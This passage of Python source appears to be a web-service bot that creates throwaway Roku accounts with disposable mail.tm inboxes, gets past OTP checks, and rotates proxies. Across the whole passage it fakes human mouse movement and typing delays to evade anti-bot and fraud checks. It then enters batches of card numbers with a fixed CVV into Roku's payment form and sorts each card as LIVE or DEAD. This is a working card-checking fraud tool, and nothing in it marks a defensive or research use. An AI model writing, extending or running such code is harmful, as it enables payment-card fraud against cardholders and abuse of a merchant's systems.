                if 'signin' not in cur and 'login' not in cur and 'otp' not in cur:
                    if any(k in cur for k in ['payment', 'account', 'home', '/my/']) or 'my.roku.com' in cur:
                        logger.info(f"   ✅ Login OK → {page.url}")
                        return True
            except Exception:
                pass

            if not otp_attempted and self._detect_otp_prompt(page):
                logger.info("🔐 OTP detectado → esperando email...")
                otp_attempted = True
                otp, _ = email_client.wait_for_otp(timeout=OTP_WAIT, ignore_ids=ignored_ids)
                if not otp:
                    logger.error("   ❌ OTP no llegó")
                    self._debug_shot(page, "otp_email_never_arrived")
                    return False
                if not self._fill_otp(page, otp):
                    logger.error("   ❌ No se pudo rellenar OTP")
                    return False
                otp_completed_at = time.time()
                natural_redirect_started_at = time.time()
                continue

            if otp_completed_at and self._visible_text(page, r'c[oó]digo (?:que ingresaste )?es incorrecto|c[oó]digo incorrecto|invalid code|incorrect code'):
                if otp_retry_count >= MAX_OTP_RETRIES:
                    return False
                logger.warning(f"   🔄 OTP incorrecto, retry {otp_retry_count+1}/{MAX_OTP_RETRIES}")
                ignored_ids.update(email_client.mark_all_seen())
                for txt in ['Reenviar código', 'Resend code', 'Resend', 'Reenviar']:
                    try:
                        btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE)).first
                        if btn.count() > 0 and btn.is_visible():
                            btn.click()
                            self._human_delay(0.8, 1.5)
                            break
                    except Exception:
                        continue
                otp, _ = email_client.wait_for_otp(timeout=OTP_WAIT, ignore_ids=ignored_ids)
                if not otp:
                    return False
                if not self._fill_otp(page, otp):
                    return False
                otp_completed_at = time.time()
                otp_retry_count += 1
                continue

            if otp_completed_at and natural_redirect_started_at:
                if time.time() - natural_redirect_started_at > POST_OTP_REDIRECT_WAIT:
                    try:
                        cur = page.url.lower()
                        if 'signin' in cur or 'login' in cur or 'otp' in cur:
                            logger.warning(f"   ⚠️ Forzando nav tras {POST_OTP_REDIRECT_WAIT}s...")
                            page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=30000)
                            time.sleep(3)
                            cur = page.url.lower()
                            if 'signin' not in cur and 'login' not in cur:
                                logger.info(f"   ✅ Login OK (forzado) → {page.url}")
                                return True
                            return False
                    except Exception as e:
                        logger.debug(f"   force nav: {e}")

            time.sleep(0.8)

        self._debug_shot(page, "login_timeout_final")
        return False

    def _check_keep_logged_in(self, page):
        for txt in [r'mantener la sesi[oó]n iniciada', r'keep me signed in',
                    r'keep me logged in', r'recordarme']:
            try:
                label = page.get_by_text(re.compile(txt, re.IGNORECASE)).first
                if label.count() == 0 or not label.is_visible():
                    continue
                try:
                    inp = label.locator('xpath=ancestor-or-self::label').locator('input[type="checkbox"]').first
                    if inp.count() > 0:
                        if inp.is_checked():
                            return True
                        inp.check(force=True, timeout=3000)
                        logger.info("   ✅ Marcado")
                        return True
                except Exception:
                    pass
                try:
                    label.click(timeout=3000)
                    return True
                except Exception:
                    pass
            except Exception:
                continue
        return False

    def login_existing_account(self, page, email, password, email_id, mailtm_password=None):
        email_client = MailTMEmail(email_id=email_id, email_addr=email, password=mailtm_password)
        logger.info(f"🔑 Login → {email}")

        mark_result = {'ids': set()}
        mark_done = threading.Event()

        def _bg_mark():
            try:
                mark_result['ids'] = email_client.mark_all_seen()
            except Exception as e:
                logger.warning(f"⚠️ mark_all_seen bg: {e}")
            finally:
                mark_done.set()

        threading.Thread(target=_bg_mark, daemon=True).start()

        try:
            page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=60000)
        except PlaywrightTimeout:
            pass
        self._human_delay(1.5, 3.0)
        self._warmup(page, seconds=4)

        if 'signin' not in page.url.lower() and 'login' not in page.url.lower():
            logger.info(f"   ✅ Ya había sesión → {page.url}")
            mark_done.wait(timeout=5)
            return True

        logger.info("   ⏳ Rellenando email...")
        if not self._try_fill(
            page,
            ['input[type="email"]', 'input#email', 'input[name="email"]', 'input[name="username"]'],
            email, "EMAIL",
        ):
            self._debug_shot(page, "login_email_fill_failed")
            return False
        self._human_delay(0.5, 1.2)

        password_visible = False
        for sel in ['input[type="password"]', 'input#password', 'input[name="password"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    password_visible = True
                    break
            except Exception:
                pass

        if not password_visible:
            for txt in ['Next', 'Siguiente', 'Continue', 'Continuar']:
                try:
                    btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                    if btn.count() > 0 and btn.first.is_visible():
                        btn.first.click()
                        self._human_delay(1.5, 2.5)
                        break
                except Exception:
                    continue
            for sel in ['input[type="password"]', 'input#password']:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible():
                        password_visible = True
                        break
                except Exception:
                    pass

        if not password_visible:
            logger.error("   ❌ No apareció campo password")
            self._debug_shot(page, "login_password_not_visible")
            return False

        if not self._try_fill(
            page,
            ['input[type="password"]', 'input#password', 'input[name="password"]'],
            password, "PASSWORD",
        ):
            self._debug_shot(page, "login_password_fill_failed")
            return False
        self._human_delay(0.5, 1.2)

        self._check_keep_logged_in(page)

        logger.info("📧 Recuperando lista de emails leídos...")
        mark_done.wait(timeout=15)
        initial_ignored = mark_result['ids']
        logger.info(f"📧 {len(initial_ignored)} mensajes ignorados")

        try:
            url_at_submit = page.url
        except Exception:
            url_at_submit = ""

        submitted = False
        for txt in ['Sign In', 'Iniciar sesión', 'Iniciar Sesión', 'Log In', 'Login',
                    'Continuar', 'Continue', 'Submit']:
            try:
                btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    box = btn.first.bounding_box()
                    if box:
                        self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                        self._human_delay(0.2, 0.5)
                    btn.first.click()
                    logger.info(f"   ✅ Clic '{txt}'")
                    submitted = True
                    break
            except Exception:
                continue

        if not submitted:
            try:
                page.keyboard.press("Enter")
                submitted = True
            except Exception:
                pass

        if not submitted:
            self._debug_shot(page, "login_submit_FAILED")
            return False

        self._human_delay(0.5, 1.0)
        self._debug_shot(page, "post_submit")

        post_submit_deadline = time.time() + 12
        submit_signal = None
        while time.time() < post_submit_deadline:
            try:
                if page.url != url_at_submit:
                    submit_signal = f"URL → {page.url[:80]}"
                    break
                if self._detect_otp_prompt(page):
                    submit_signal = "OTP prompt visible"
                    break
                for pat in [r'unusual activity', r'actividad inusual',
                            r'suspicious', r'sospechos',
                            r'too many (?:attempts|requests)', r'demasiados intentos',
                            r'captcha', r'blocked', r'bloquead[oa]']:
                    if self._visible_text(page, pat):
                        submit_signal = f"block:{pat}"
                        logger.warning(f"   🚨 Bloqueo: '{pat}'")
                        break
                if submit_signal:
                    break
            except Exception:
                pass
            time.sleep(0.3)

        if submit_signal and submit_signal.startswith("block:"):
            self._debug_shot(page, "login_blocked")
            return False

        return self._wait_login_outcome(
            page, email_client, timeout=OTP_WAIT + 30,
            initial_ignore_ids=initial_ignored,
        )

    # ── NAVEGACIÓN ────────────────────────────────────────────
    def _ensure_login_after_reload(self, page, account_info):
        if not self._page_is_auth(page):
            return True
        try:
            ok = self.login_existing_account(
                page, account_info['email'], account_info['password'],
                account_info.get('email_id'), account_info.get('mailtm_password'),
            )
            if ok and 'payment/account' not in page.url.lower():
                try:
                    page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                    self._human_delay(1.0, 2.0)
                except Exception:
                    pass
            return ok
        except Exception as e:
            logger.error(f"   ❌ Excepción re-login: {e}")
            return False

    def _navigate_to_payment_page(self, page, account_info=None):
        if self._page_is_auth(page):
            if account_info and account_info.get('password'):
                try:
                    return self.login_existing_account(
                        page, account_info['email'], account_info['password'],
                        account_info.get('email_id'), account_info.get('mailtm_password'),
                    )
                except Exception as e:
                    logger.error(f"   ❌ Re-login excepción: {e}")
            return False

        if 'payment/account' in page.url.lower():
            st = self._wait_for_login_state(page, timeout_s=3)
            if st == 'logged_in':
                return True
            if st == 'auth':
                return False
            try:
                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(1.0, 2.0)
                st = self._wait_for_login_state(page, timeout_s=5)
                return st != 'auth'
            except Exception:
                return False

        if 'my.roku.com/account' not in page.url.lower():
            try:
                page.goto(ROKU_ACCOUNT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(1.0, 2.0)
            except PlaywrightTimeout:
                pass

        if self._page_is_auth(page):
            return False

        try:
            payment_btn = page.locator(
                'p[data-cy="payment-title"], '
                'a[href*="/payment"], '
                'button:has-text("Actualizar métodos de pago")'
            ).first
            if payment_btn.count() > 0 and payment_btn.is_visible():
                payment_btn.click()
                self._human_delay(1.0, 2.0)
        except Exception:
            pass

        if 'payment/account' not in page.url.lower():
            try:
                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                self._human_delay(0.8, 1.5)
            except PlaywrightTimeout:
                pass

        st = self._wait_for_login_state(page, timeout_s=3)
        return st in ('logged_in', 'unknown')

    def _ensure_modal_ready(self, page, account_info=None):
        if self._modal_is_open(page):
            return True
        if not self._navigate_to_payment_page(page, account_info=account_info):
            self._debug_shot(page, "nav_failed_final")
            return False
        if self._modal_is_open(page):
            return True
        if self._open_card_panel_normal(page):
            return True
        if self._click_replace_payment_method(page):
            return True

        reload_ok = False
        try:
            page.reload(wait_until='domcontentloaded', timeout=15000)
            reload_ok = True
            self._human_delay(1.0, 2.0)
        except Exception as e:
            logger.warning(f"   ⚠️ Reload falló: {e}")
        if not reload_ok:
            return False
        if self._page_is_auth(page):
            if account_info and not self._ensure_login_after_reload(page, account_info):
                return False
        return self._open_card_panel_normal(page)

    # ── PAYMENT FLOW ──────────────────────────────────────────
    def _process_payment(self, page, cards, account_info=None):
        PP = self.PAYMENT_PAUSE
        logger.info(f"💰 Iniciando pago ({len(cards)} tarjeta(s))...")
        self._last_result_screenshot = None
        self._human_settle(page, seconds=2)

        if not self._ensure_modal_ready(page, account_info=account_info):
            self._ensure_screenshot(page, "modal_open_failed")
            return [], 'panel_open_failed'

        has_live = False
        last_exp = None
        results = []
        close_reason = None

        for idx, card_line in enumerate(cards):
            parts = card_line.split('|')
            if len(parts) < 4:
                continue
            card_number, exp_month, exp_year = parts[0], parts[1], parts[2]
            if len(exp_year) == 3:
                exp_year = "2030"
            exp_date = f"{exp_month}/{exp_year}"
            card_last4 = card_number[-4:]
            logger.info(f"   💳 Tarjeta {idx + 1}/{len(cards)}: ****{card_last4}")

            final_result = 'UNKNOWN'
            final_reason = 'not_processed'

            for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                try:
                    if not self._modal_is_open(page):
                        if has_live:
                            self._click_replace_payment_method(page)
                        else:
                            self._open_card_panel_normal(page)
                        self._human_delay(PP, PP * 1.2)

                    if not self._fill_card_number_smart(page, card_number):
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'fill_card_number_failed'
                        break

                    if idx == 0 or exp_date != last_exp:
                        if self._fill_mui_input(
                            page, ['input#roku-pay-card-form-expiration'],
                            exp_date, "Fecha exp",
                        ):
                            last_exp = exp_date

                    self._fill_mui_input(
                        page, ['input#roku-pay-card-form-cvv'], FIXED_CVV, "CVV",
                    )
                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'save_button_failed'
                        break

                    status, reason = self._detect_payment_result(page, card_last4, timeout=20)
                    final_result = status
                    final_reason = reason

                    if status == 'LIVE':
                        has_live = True
                        try:
                            self._close_modal_x(page)
                        except Exception:
                            pass
                        break
                    elif status == 'DEAD':
                        break
                    elif status == 'ERROR_TEMP':
                        self._close_modal_x(page)
                        reload_ok = False
                        try:
                            page.reload(wait_until='domcontentloaded', timeout=15000)
                            reload_ok = True
                        except Exception as e:
                            logger.warning(f"   ⚠️ Reload falló: {e}")
                        if not reload_ok:
                            final_reason = 'reload_timeout_page_dead'
                            close_reason = 'reload_timeout_page_dead'
                            break
                        self._human_delay(1.0, 2.0)
                        if account_info and self._page_is_auth(page):
                            if not self._ensure_login_after_reload(page, account_info):
                                final_reason = 'relogin_failed'
                                break
                        if 'payment/account' not in page.url.lower():
                            try:
                                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                                self._human_delay(1.0, 2.0)
                            except Exception:
                                pass
                        break
                    else:
                        break

                except Exception as e:
                    logger.error(f"   ❌ Error intento {attempt}: {e}")
                    try:
                        self._close_modal_x(page)
                    except Exception:
                        pass
                    if attempt >= MAX_RETRIES_PER_CARD:
                        final_reason = f'exception: {str(e)[:80]}'
                        break
                    continue

            results.append({'card': f"****{card_last4}", 'status': final_result, 'reason': final_reason})
            logger.info(f"   📌 ****{card_last4} → {final_result} ({final_reason})")

            if final_result == 'ERROR_TEMP':
                self._consecutive_temp_errors += 1
                if self._consecutive_temp_errors >= MAX_CONSECUTIVE_TEMP_ERRORS:
                    close_reason = 'consecutive_temp_errors'
                    break
            else:
                self._consecutive_temp_errors = 0

            self._human_delay(PP, PP * 1.2)

        if not self._last_result_screenshot:
            self._ensure_screenshot(page, close_reason or "batch_done_no_screenshot")
        return results, close_reason


# ═══════════════════════════════════════════════════════════════════
# CREATOR — signup (efímero, parte del flujo create-and-check)
# ═══════════════════════════════════════════════════════════════════
class RokuCreator(RokuBase):
    def __init__(self, headless=True):
        super().__init__(headless)
        self.url = ROKU_SIGNUP_URL

    def _detect_captcha(self, page):
        for kw in ['verifica que eres humano', 'verificar que eres humano',
                   'verify you are human', 'soy humano', "i'm human",
                   'no soy un robot', 'presiona y mantén', 'press and hold',
                   'completa el captcha', 'complete the captcha']:
            try:
                loc = page.get_by_text(re.compile(kw, re.IGNORECASE))
                if loc.count() > 0:
                    for i in range(loc.count()):
                        try:
                            if loc.nth(i).is_visible(timeout=300):
                                logger.warning(f"🚨 Captcha detectado: '{kw}'")
                                return True
                        except Exception:
                            continue
            except Exception:
                pass
        return False

    def _fill_registration(self, page, email):
        page.wait_for_selector('input', timeout=30000)
        self._human_delay(2.0, 4.0)
        self._warmup(page, seconds=6)

        logger.info("▶️ EMAIL...")
        self._try_fill(page, ['input[type="email"]', 'input#email'], email, "EMAIL")
        self._human_delay(1.0, 2.0)
        self._jiggle(page)

        logger.info("▶️ NOMBRE...")
        self._try_fill(page, ['input#firstname'], FIXED_NAME, "NOMBRE")
        self._human_delay(0.5, 1.2)

        logger.info("▶️ APELLIDO...")
        self._try_fill(page, ['input#lastname'], FIXED_LASTNAME, "APELLIDO")
        self._human_delay(0.5, 1.2)

        logger.info("▶️ PASSWORD...")
        self._try_fill(page, ['input#password'], FIXED_PASSWORD, "PASSWORD")
        self._human_delay(1.0, 2.0)
        self._jiggle(page)

        logger.info("▶️ FECHA...")
        self._select_option_safe(page.locator('select#birthMonth').first,
                                  [FIXED_BIRTH_MONTH, '01'], ['Enero'], 'birthMonth')
        self._human_delay(0.4, 0.8)
        self._select_option_safe(page.locator('select#birthDay').first,
                                  [FIXED_BIRTH_DAY, '15'], ['15'], 'birthDay')
        self._human_delay(0.4, 0.8)
        self._select_option_safe(page.locator('select#birthYear').first,
                                  [FIXED_BIRTH_YEAR, '1990'], ['1990'], 'birthYear')
        self._human_delay(0.8, 1.5)

        logger.info("▶️ SEXO...")
        self._select_option_safe(page.locator('select#gender').first,
                                  FIXED_GENDER_VALUES, ['Masculino', 'Male', 'M'], 'gender')
        self._human_delay(0.8, 1.5)
        self._jiggle(page)

        logger.info("▶️ CHECKBOXES...")
        for cb_id in ['ageAgreement', 'termsAndConditionsAgreement',
                      'latamPrivacyAgreement', 'newsLetterAgreement']:
            loc = page.locator(f'input#{cb_id}').first
            if loc.count() > 0:
                try:
                    loc.check(force=True, timeout=3000)
                except Exception:
                    pass
                self._human_delay(0.4, 0.9)
        self._human_delay(1.0, 2.0)

    def submit_registration(self, page):
        """Hace clic en Continuar y espera URL change o captcha. Retorna True si OK."""
        url_before = page.url
        btn = page.get_by_role("button", name=re.compile(r"Continuar", re.IGNORECASE))
        if btn.count() > 0:
            box = btn.first.bounding_box()
            if box:
                self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                self._human_delay(0.3, 0.7)
            btn.first.click()
            logger.info("   ✅ Clic 'Continuar'")

        url_changed = False
        try:
            page.wait_for_url(
                lambda url: url != url_before,
                timeout=30000,
                wait_until="domcontentloaded",
            )
            url_changed = True
            logger.info(f"📍 URL cambió a: {page.url}")
        except PlaywrightTimeout:
            logger.warning(f"⚠️ URL sin cambio. Actual: {page.url}")

        if url_changed:
            return True

        if self._detect_captcha(page):
            logger.warning("=" * 60)
            logger.warning("🚨 CAPTCHA — resuélvelo manualmente")
            logger.warning(f"⏳ Tienes {CAPTCHA_WAIT}s...")
            logger.warning("=" * 60)
            start = time.time()
            while time.time() - start < CAPTCHA_WAIT:
                time.sleep(3)
                try:
                    if page.url != url_before:
                        logger.info(f"✅ Captcha resuelto → {page.url}")
                        return True
                except Exception:
                    pass
            logger.error("⏰ Captcha no resuelto")
            return False

        logger.warning("   ⚠️ URL sin cambio ni captcha")
        return False


# ═══════════════════════════════════════════════════════════════════
# WORKER OPERATIONS
# ═══════════════════════════════════════════════════════════════════
def _w_create_session():
    """Checker: abre sesión de login con una cuenta ready del store."""
    tried = []
    for attempt in range(1, MAX_ACCOUNT_RETRIES + 1):
        account = account_store.get_next_ready(exclude_emails=tried)
        if not account:
            logger.error(f"❌ get_next_ready None. Stats: {account_store.stats()}")
            return None, None
        email = account['email']
        email_id = account.get('email_id')
        mailtm_password = account.get('mailtm_password')
        tried.append(email)
        logger.info(f"═══ [crear sesión] {attempt}/{MAX_ACCOUNT_RETRIES} cuenta={email} ═══")
        checker = RokuPaymentChecker(headless=HEADLESS)
        playwright = browser = context = page = None
        try:
            playwright = sync_playwright().start()
            browser = checker._launch_browser(playwright)
            proxy_config = _build_proxy_config()
            context = checker._new_context(browser, proxy_config=proxy_config, sticky=False)
            page = context.new_page()
            login_ok = checker.login_existing_account(
                page, email, account['password'], email_id, mailtm_password,
            )
            if not login_ok:
                logger.warning("   ⚠️ Login falló → ready y probar siguiente")
                account_store.mark_ready(email, "login_failed_retry_available")
                checker._cleanup(page, context, browser, playwright)
                continue
            logger.info(f"⏳ Settle {POST_LOGIN_SETTLE}s después de login OK...")
            time.sleep(POST_LOGIN_SETTLE)
            try:
                checker._human_settle(page, seconds=2)
            except Exception:
                pass
            _worker_state.update({
                'checker': checker, 'playwright': playwright, 'browser': browser,
                'context': context, 'page': page, 'account_email': email,
                'account_password': account['password'], 'email_id': email_id,
                'mailtm_password': mailtm_password,
                'created_at': datetime.now(), 'last_used_at': datetime.now(),
            })
            logger.info(f"✅ Sesión creada: {email}")
            return email, page
        except Exception as e:
            logger.error(f"❌ Excepción creando sesión: {e}")
            try:
                checker._cleanup(page, context, browser, playwright)
            except Exception:
                pass
            try:
                account_store.mark_ready(email, f"create_session_error: {str(e)[:60]}")
            except Exception:
                pass
            continue
    return None, None


def _w_close_session(reason="session_closed"):
    if _worker_state['page']:
        email = _worker_state['account_email']
        logger.info(f"🔒 Cerrando sesión de {email} (reason={reason})")
        try:
            if email:
                account_store.mark_ready(email, reason)
        except Exception as e:
            logger.warning(f"⚠️ No se pudo marcar ready: {e}")

    def _close_with_timeout(obj, closer, name, tmo_s):
        if not obj:
            return True
        done = threading.Event()

        def _run():
            try:
                closer(obj)
            except Exception:
                pass
            finally:
                done.set()

        t = threading.Thread(target=_run, daemon=True)
        t.start()
        if not done.wait(timeout=tmo_s):
            logger.warning(f"⚠️ {name}.close() timeout tras {tmo_s}s")
            return False
        return True

    _close_with_timeout(_worker_state.get('page'), lambda o: o.close(), 'page', 8)
    _close_with_timeout(_worker_state.get('context'), lambda o: o.close(), 'context', 8)
    ok_browser = _close_with_timeout(_worker_state.get('browser'), lambda o: o.close(), 'browser', 12)
    _close_with_timeout(_worker_state.get('playwright'), lambda o: o.stop(), 'playwright', 8)

    if not ok_browser:
        _kill_orphan_chromium(reason=reason)

    _worker_state.update({k: None for k in _worker_state})


def _w_is_alive():
    if not _worker_state['page']:
        return False
    try:
        url = _worker_state['page'].url or ""
        if _url_is_auth(url):
            _w_close_session("session_expired_signin")
            return False
        _ = _worker_state['page'].url
        return True
    except Exception as e:
        _w_close_session("browser_died")
        return False


def _w_session_status():
    alive = _w_is_alive()
    return {
        'active': alive,
        'account': _worker_state['account_email'] if alive else None,
        'created_at': _worker_state['created_at'].isoformat() if _worker_state['created_at'] else None,
        'last_used_at': _worker_state['last_used_at'].isoformat() if _worker_state['last_used_at'] else None,
    }


def _w_process_payment(cards):
    """Checker mode: usa la sesión existente o crea una del store."""
    if not _w_is_alive():
        if _worker_state['page'] or _worker_state['account_email']:
            _w_close_session(reason="browser_died_preflight")
        email, page = _w_create_session()
        if not page:
            return {
                'ok': False, 'no_accounts': True,
                'stats': account_store.stats(),
                'card_results': [], 'email': None, 'close_reason': None,
                'screenshot': None, 'screenshot_reason': None, 'screenshot_card': None,
            }

    checker = _worker_state['checker']
    page = _worker_state['page']
    email = _worker_state['account_email']
    account_info = {
        'email': email,
        'password': _worker_state.get('account_password'),
        'email_id': _worker_state.get('email_id'),
        'mailtm_password': _worker_state.get('mailtm_password'),
    }
    logger.info(f"🌐 [check-card] {len(cards)} tarjeta(s)")

    try:
        card_results, close_reason = checker._process_payment(page, cards, account_info=account_info)
    except Exception as e:
        logger.error(f"❌ Error en payment: {e}")
        try:
            checker._ensure_screenshot(page, f"exception_{str(e)[:30]}")
        except Exception:
            pass
        _w_close_session(f"process_payment_exception: {str(e)[:60]}")
        return {
            'ok': False, 'no_accounts': False,
            'reason': f'exception: {str(e)[:100]}',
            'card_results': [], 'email': email, 'close_reason': None,
            'screenshot': checker._last_result_screenshot,
            'screenshot_reason': checker._last_result_reason,
            'screenshot_card': checker._last_result_card,
        }

    try:
        checker._ensure_screenshot(page, close_reason or "batch_end")
    except Exception:
        pass

    if close_reason:
        _w_close_session(close_reason)
    else:
        try:
            if checker._page_is_auth(page):
                _w_close_session("ended_in_signin")
                close_reason = "ended_in_signin"
        except Exception:
            pass

    return {
        'ok': True, 'no_accounts': False,
        'card_results': card_results, 'email': email, 'close_reason': close_reason,
        'screenshot': checker._last_result_screenshot,
        'screenshot_reason': checker._last_result_reason,
        'screenshot_card': checker._last_result_card,
    }


def _w_warm_session():
    if _w_is_alive():
        return {'success': True, 'status': 'ALREADY_ACTIVE',
                'session_account': _worker_state['account_email']}
    email, page = _w_create_session()
    if not page:
        return {'success': False, 'status': 'NO_ACCOUNTS', 'stats': account_store.stats()}
    return {'success': True, 'status': 'SESSION_READY', 'email': email, 'url': page.url}


def _w_end_session():
    _w_close_session("manual_end_session")
    return {'success': True}


# ═══════════════════════════════════════════════════════════════════
# CREATE-AND-CHECK EFÍMERO (creator mode)
# ═══════════════════════════════════════════════════════════════════
def _w_create_signup_and_check(cards):
    """
    Flujo completo en un solo intento:
    1. Crear email mail.tm
    2. Signup en Roku (proxy sticky)
    3. Verificar/login si es necesario (con OTP)
    4. Navegar a payment
    5. Procesar tarjetas
    6. Descartar cuenta (NO se guarda en account_store)
    
    Retorna dict con resultado. Nunca persiste.
    """
    playwright = browser = context = page = None
    creator = None
    checker = None
    email = None
    email_id = None
    mailtm_password = None

    try:
        # ── 1. Crear email efímero ────────────────────────────
        email_client = MailTMEmail()
        email, email_id = email_client.create()
        if not email:
            return {'ok': False, 'error': 'no_email_created', 'stage': 'email_create'}
        mailtm_password = email_client.password
        logger.info(f"📧 Email efímero creado: {email}")

        # ── 2. Browser + proxy sticky (misma IP todo el flujo) ─
        creator = RokuCreator(headless=HEADLESS)
        checker = RokuPaymentChecker(headless=HEADLESS)

        playwright = sync_playwright().start()
        browser = creator._launch_browser(playwright)
        sticky_sid = secrets.token_hex(6)
        proxy_config = _build_proxy_config(sticky_session_id=sticky_sid)
        context = creator._new_context(browser, proxy_config=proxy_config, sticky=True)
        page = context.new_page()

        # ── 3. Signup ─────────────────────────────────────────
        logger.info(f"🌐 Navegando a signup: {creator.url}")
        page.goto(creator.url, wait_until='domcontentloaded', timeout=60000)
        creator._human_delay(2.0, 4.0)
        creator._warmup(page, seconds=8)

        logger.info(f"📝 Rellenando formulario de signup")
        creator._fill_registration(page, email)

        logger.info(f"📤 Enviando signup")
        if not creator.submit_registration(page):
            creator._debug_shot(page, "signup_submit_failed")
            return {
                'ok': False, 'error': 'signup_failed',
                'stage': 'signup_submit', 'email': email,
                'screenshot': None,
            }

        creator._human_settle(page, seconds=5)
        logger.info(f"📍 Después de signup: {page.url}")

        # ── 4. Verificar login (o hacer login si requiere OTP) ─
        st = checker._wait_for_login_state(page, timeout_s=5)
        logger.info(f"📊 Estado post-signup: {st}")

        if st == 'auth':
            logger.info("🔑 Post-signup requiere login explícito")
            login_ok = checker.login_existing_account(
                page, email, FIXED_PASSWORD, email_id, mailtm_password,
            )
            if not login_ok:
                checker._debug_shot(page, "post_signup_login_failed")
                return {
                    'ok': False, 'error': 'post_signup_login_failed',
                    'stage': 'post_signup_login', 'email': email,
                    'screenshot': None,
                }
        elif st != 'logged_in':
            logger.warning(f"⚠️ Estado inesperado: {st}. Forzando nav a payment...")
            try:
                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=30000)
            except PlaywrightTimeout:
                pass
            checker._human_delay(1.5, 3.0)

        # ── 5. Navegar explícitamente a payment page ──────────
        account_info = {
            'email': email, 'password': FIXED_PASSWORD,
            'email_id': email_id, 'mailtm_password': mailtm_password,
        }

        if 'payment/account' not in page.url.lower():
            logger.info(f"🌐 Navegando a payment page...")
            if not checker._navigate_to_payment_page(page, account_info=account_info):
                checker._debug_shot(page, "cannot_reach_payment")
                return {
                    'ok': False, 'error': 'cannot_reach_payment',
                    'stage': 'navigate_payment', 'email': email,
                    'screenshot': None,
                }

        checker._human_settle(page, seconds=2)

        # ── 6. Procesar tarjetas ──────────────────────────────
        logger.info(f"💳 Procesando {len(cards)} tarjeta(s) con cuenta efímera")
        card_results, close_reason = checker._process_payment(
            page, cards, account_info=account_info
        )

        try:
            checker._ensure_screenshot(page, close_reason or "batch_end")
        except Exception:
            pass

        logger.info(f"✅ Flujo completado. Cuenta {email} descartada (no guardada)")

        return {
            'ok': True,
            'email': email,
            'email_ephemeral': True,  # indica que NO se guardó
            'card_results': card_results,
            'close_reason': close_reason,
            'screenshot': checker._last_result_screenshot,
            'screenshot_reason': checker._last_result_reason,
            'screenshot_card': checker._last_result_card,
        }

    except Exception as e:
        logger.error(f"❌ Excepción en create-and-check: {e}")
        try:
            if checker:
                checker._debug_shot(page, f"exception_{str(e)[:30]}")
        except Exception:
            pass
        return {
            'ok': False,
            'error': f'exception: {str(e)[:200]}',
            'stage': 'unknown',
            'email': email,
            'email_ephemeral': True,
            'screenshot': checker._last_result_screenshot if checker else None,
        }

    finally:
        # Cleanup SIEMPRE — no persistir cuenta
        try:
            if checker:
                checker._cleanup(page, context, browser, playwright)
            elif creator:
                creator._cleanup(page, context, browser, playwright)
        except Exception:
            pass


def _w_create_and_check_with_retry(cards, max_accounts=1):
    """
    Reintenta con cuentas efímeras frescas hasta tener éxito o agotar max_accounts.
    Acumula resultados de tarjetas exitosas entre intentos (no re-procesa LIVE/DEAD).
    """
    all_results = []
    processed_cards = set()
    last_error = None
    last_email = None
    last_screenshot = None
    last_screenshot_reason = None
    last_screenshot_card = None

    # Extrae las cards pendientes (las que no están LIVE/DEAD aún)
    def _pending():
        return [c for c in cards if c not in processed_cards]

    for attempt in range(1, max_accounts + 1):
        pending = _pending()
        if not pending:
            logger.info(f"✅ Todas las tarjetas procesadas tras {attempt-1} cuenta(s)")
            break

        logger.info(f"🔁 [create-and-check] Intento {attempt}/{max_accounts} "
                    f"({len(pending)} tarjeta(s) pendiente(s))")

        result = _w_create_signup_and_check(pending)
        last_email = result.get('email')

        if result.get('ok'):
            attempt_results = result.get('card_results', [])
            for r in attempt_results:
                all_results.append(r)
                # Marca como procesada si el resultado es definitivo
                if r['status'] in ('LIVE', 'DEAD'):
                    # Buscar la card original por last4
                    for c in pending:
                        if c.split('|')[0][-4:] == r['card'].replace('****', ''):
                            processed_cards.add(c)
                            break
            # Guardar screenshot del último intento exitoso
            last_screenshot = result.get('screenshot')
            last_screenshot_reason = result.get('screenshot_reason')
            last_screenshot_card = result.get('screenshot_card')
        else:
            last_error = result.get('error', 'unknown')
            logger.warning(f"⚠️ Intento {attempt} falló: {last_error} (etapa: {result.get('stage')})")
            # Continúa con siguiente cuenta

    return {
        'ok': len(all_results) > 0,
        'email': last_email,
        'email_ephemeral': True,
        'card_results': all_results,
        'attempts': min(max_accounts, attempt),
        'error': last_error if not all_results else None,
        'screenshot': last_screenshot,
        'screenshot_reason': last_screenshot_reason,
        'screenshot_card': last_screenshot_card,
    }


# ================================================================
# ENDPOINTS
# ================================================================
@app.route('/')
def index():
    return jsonify({
        "status": "online", "version": "9.1", "mode": MODE,
        "headless": HEADLESS, "slow_mo": SLOW_MO,
        "proxy_enabled": PROXY_ENABLED,
        "session_active": _worker_state['page'] is not None,
        "session_account": _worker_state['account_email'],
        "account_stats": account_store.stats(),
        "mode_description": (
            "CHECKER: login con cuenta existente → procesar tarjetas"
            if MODE == 'checker' else
            "CREATOR: crear cuenta efímera → check tarjetas → descartar (nunca persiste)"
        ),
    })


@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({
        'status': 'online', 'version': '9.1', 'mode': MODE,
        'headless': HEADLESS, 'slow_mo': SLOW_MO,
        'proxy_enabled': PROXY_ENABLED,
        'proxy_host': PROXY_HOST if PROXY_ENABLED else None,
        'session_active': _worker_state['page'] is not None,
        'session_account': _worker_state['account_email'],
        'account_stats': account_store.stats(),
